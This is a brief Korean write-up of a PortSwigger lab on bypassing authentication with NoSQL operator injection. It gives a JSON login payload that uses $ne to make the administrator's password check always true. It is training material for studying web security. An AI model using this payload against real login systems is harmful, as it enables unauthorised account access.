# NoSQL 연산자 인젝션으로 인증 우회하기

- 원문: [Lab](https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-bypass-authentication)
- 난이도: 🟢 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

NoSQL 연산자 인젝션으로 인증 우회.

## 풀이

비밀번호를 연산자 객체로 바꾼다.

```
{"username":"administrator","password":{"$ne":"x"}}
```

## 포인트

- `$ne` 등으로 비밀번호 조건을 항상 참으로.
